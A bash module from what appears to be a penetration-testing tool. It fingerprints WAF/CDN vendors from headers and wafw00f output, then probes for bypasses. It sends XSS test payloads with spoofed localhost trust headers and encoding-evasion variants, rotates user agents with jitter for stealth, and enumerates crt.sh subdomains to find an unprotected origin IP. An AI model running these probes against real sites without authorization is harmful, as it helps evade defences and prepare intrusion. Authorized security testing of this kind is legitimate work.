#!/usr/bin/env bash
# WAF/CDN detection and non-destructive bypass probing.

waf_check() {
  local url="$1"
  local out="$2"
  local name=""
  local hdr

  if command -v wafw00f >/dev/null 2>&1; then
    wafw00f "$url" 2>/dev/null > "$out/waf.txt"
    name=$(grep -iE "is behind" "$out/waf.txt" | sed -E 's/.*is behind (a |an )?//I; s/ WAF.*//I' | head -1)
  fi

  hdr=$(curl -skI --max-time 15 -A "$(rand_ua)" "$url" 2>/dev/null)
  case "$(printf '%s' "$hdr" | tr 'A-Z' 'a-z')" in
    *cloudflare*|*cf-ray*) name="${name:-Cloudflare}" ;;
  esac
  printf '%s' "$hdr" | grep -qiE "akamaighost|akamai"      && name="${name:-Akamai}"
  printf '%s' "$hdr" | grep -qiE "sucuri"                  && name="${name:-Sucuri}"
  printf '%s' "$hdr" | grep -qiE "incapsula|imperva|visid" && name="${name:-Imperva/Incapsula}"
  printf '%s' "$hdr" | grep -qiE "awselb|x-amz|x-amzn"     && name="${name:-AWS}"
  printf '%s' "$hdr" | grep -qiE "barracuda"               && name="${name:-Barracuda}"
  printf '%s' "$hdr" | grep -qiE "f5-|big-?ip|x-waf"       && name="${name:-F5 BIG-IP}"

  if [ -n "$name" ]; then
    printf '%s' "$name" > "$out/.waf"
    issue "WAF/CDN detected: $name (switching to stealth + running bypass probes)"
    return 0
  fi
  return 1
}

waf_bypass() {
  local url="$1"
  local out="$2"
  local host payload base b
  host="$(host_of "$url")"
  : > "$out/waf_bypass.txt"

  payload='?z=%3Cscript%3Ealert(1)%3C/script%3E'
  base=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 15 -A "$(rand_ua)" "$url/$payload")
  echo "payload baseline status: $base" >> "$out/waf_bypass.txt"

  echo "== header-based origin/trust spoofing ==" >> "$out/waf_bypass.txt"
  for h in \
    "X-Forwarded-For: 127.0.0.1" \
    "X-Originating-IP: 127.0.0.1" \
    "X-Real-IP: 127.0.0.1" \
    "X-Forwarded-Host: localhost" \
    "X-Client-IP: 127.0.0.1" \
    "X-Remote-Addr: 127.0.0.1" \
    "X-Forwarded-For: 127.0.0.1, 127.0.0.1" \
    "CF-Connecting-IP: 127.0.0.1"
  do
    b=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 15 -A "$(rand_ua)" -H "$h" "$url/$payload")
    jitter
    echo "  [$h] -> $b" >> "$out/waf_bypass.txt"
    if { [ "$base" = "403" ] || [ "$base" = "406" ] || [ "$base" = "501" ]; } && [ "$b" = "200" ]; then
      low "WAF bypass candidate: header '$h' turned blocked payload ($base) into 200"
    fi
  done

  echo "== payload-encoding evasion ==" >> "$out/waf_bypass.txt"
  for enc in '%253Cscript%253E' '%3CscRipt%3E' '<scr%00ipt>' '%uff1cscript%uff1e' '<img/src/onerror=alert(1)>'; do
    b=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 15 -A "$(rand_ua)" "$url/?z=$enc")
    jitter
    echo "  [$enc] -> $b" >> "$out/waf_bypass.txt"
    if [ "$base" = "403" ] && [ "$b" = "200" ]; then
      low "WAF bypass candidate: encoding '$enc' returned 200 (baseline $base)"
    fi
  done

  echo "== origin-IP discovery ==" >> "$out/waf_bypass.txt"
  local edge_ip subs ip title_base
  edge_ip=$(dig +short "$host" A 2>/dev/null | head -1)
  title_base=$(curl -sk --max-time 15 -A "$(rand_ua)" "$url" 2>/dev/null | grep -oiE '<title>[^<]*' | head -1)

  subs=$(curl -s --max-time 25 "https://crt.sh/?q=%25.$host&output=json" 2>/dev/null \
    | python3 -I -c '
import json, sys
try:
    d = json.load(sys.stdin)
except Exception:
    sys.exit()
s = set()
for r in d:
    for n in str(r.get("name_value", "")).split("\n"):
        n = n.strip().lstrip("*.")
        if n:
            s.add(n)
print("\n".join(sorted(s)))
' 2>/dev/null | head -40)

  : > "$out/origin_candidates.txt"
  for s in $subs; do
    ip=$(dig +short "$s" A 2>/dev/null | grep -E '^[0-9]' | head -1)
    [ -n "$ip" ] && [ "$ip" != "$edge_ip" ] && echo "$ip $s" >> "$out/origin_candidates.txt"
  done
  sort -u "$out/origin_candidates.txt" -o "$out/origin_candidates.txt" 2>/dev/null

  while read -r ip s; do
    [ -n "$ip" ] || continue
    if ! scope_allows "$ip"; then
      echo "  candidate $ip ($s) skipped: out of scope" >> "$out/waf_bypass.txt"
      continue
    fi
    local t
    t=$(curl -sk --max-time 12 -A "$(rand_ua)" --resolve "$host:443:$ip" "https://$host/" 2>/dev/null | grep -oiE '<title>[^<]*' | head -1)
    jitter
    echo "  candidate $ip ($s) title=$t" >> "$out/waf_bypass.txt"
    if [ -n "$t" ] && [ "$t" = "$title_base" ]; then
      low "possible ORIGIN IP (WAF bypass): $ip serves the same site as $host directly"
    fi
  done < "$out/origin_candidates.txt"

  ok "WAF bypass probes -> $out/waf_bypass.txt (+ origin_candidates.txt)"
  note "If an origin IP or header works, re-run against it to bypass the CDN/WAF."
}
